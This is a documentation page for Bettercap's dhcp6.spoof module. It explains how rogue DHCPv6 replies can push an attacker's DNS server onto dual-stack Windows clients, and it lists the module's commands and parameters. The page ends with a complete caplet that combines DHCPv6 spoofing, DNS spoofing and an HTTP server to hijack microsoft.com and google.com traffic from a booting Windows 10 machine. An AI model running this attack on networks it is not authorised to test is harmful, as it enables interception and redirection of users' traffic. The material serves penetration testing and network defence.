---
title: DHCPv6 spoofing and DNS security (dhcp6.spoof)
description: Learn how unexpected DHCPv6 configuration affects DNS settings and which changes defenders should investigate on dual-stack networks.
sidebar:
  label: dhcp6.spoof
---

Bettercap’s **dhcp6.spoof** module models an unexpected DHCPv6 reply on a Windows network. The [DNS server option](https://www.rfc-editor.org/rfc/rfc3646.html#section-3) lists recursive resolvers for the client.

An affected client can adopt an unexpected DNS server ([details](https://blog.fox-it.com/2018/01/11/mitm6-compromising-ipv4-networks-via-ipv6/)).

:::note
This module must be used together with [dns.spoof](/modules/ethernet/spoofers/dnsspoof/) module in order to be effective.

:::

A dual-stack device can receive DNS configuration over IPv6 while retaining a working IPv4 connection. Check resolver changes and server identity against the approved configuration.

See [DHCPv6 and router controls](/modules/ethernet/spoofers/introduction/#available-spoofing-modules).

## How Tos

- [How to Hack IPv6 with NDP and DHCPv6 Spoofing](/how-to/network/ipv6-ndp-dhcpv6-spoofing/)

## Commands

### `dhcp6.spoof on`

Start the DHCPv6 spoofer in the background.

### `dhcp6.spoof off`

Stop the DHCPv6 spoofer in the background.

## Parameters

| Parameter             | Default                                                          | Description                                      |
| --------------------- | ---------------------------------------------------------------- | ------------------------------------------------ |
| `dhcp6.spoof.domains` | `microsoft.com, google.com, facebook.com, apple.com, twitter.com` | Comma separated values of domain names to spoof. |

## Examples

The following is the [mitm6.cap](https://github.com/bettercap/caplets/blob/master/mitm6.cap) caplet performing the full DHCPv6 attack versus a Windows 10 machine which is booting:

```bash
# let's spoof Microsoft and Google ^_^
set dns.spoof.domains microsoft.com, google.com
set dhcp6.spoof.domains microsoft.com, google.com

# every http request to the spoofed hosts will come to us
# let's give em some contents
set http.server.path /var/www/something

# serve files
http.server on
# redirect DNS request by spoofing DHCPv6 packets
dhcp6.spoof on
# send spoofed DNS replies ^_^
dns.spoof on

# set a custom prompt for ipv6
set $ {by}{fw}{cidr} {fb}> {env.iface.ipv6} {reset} {bold}» {reset}
# clear the events buffer and the screen
events.clear
clear
```
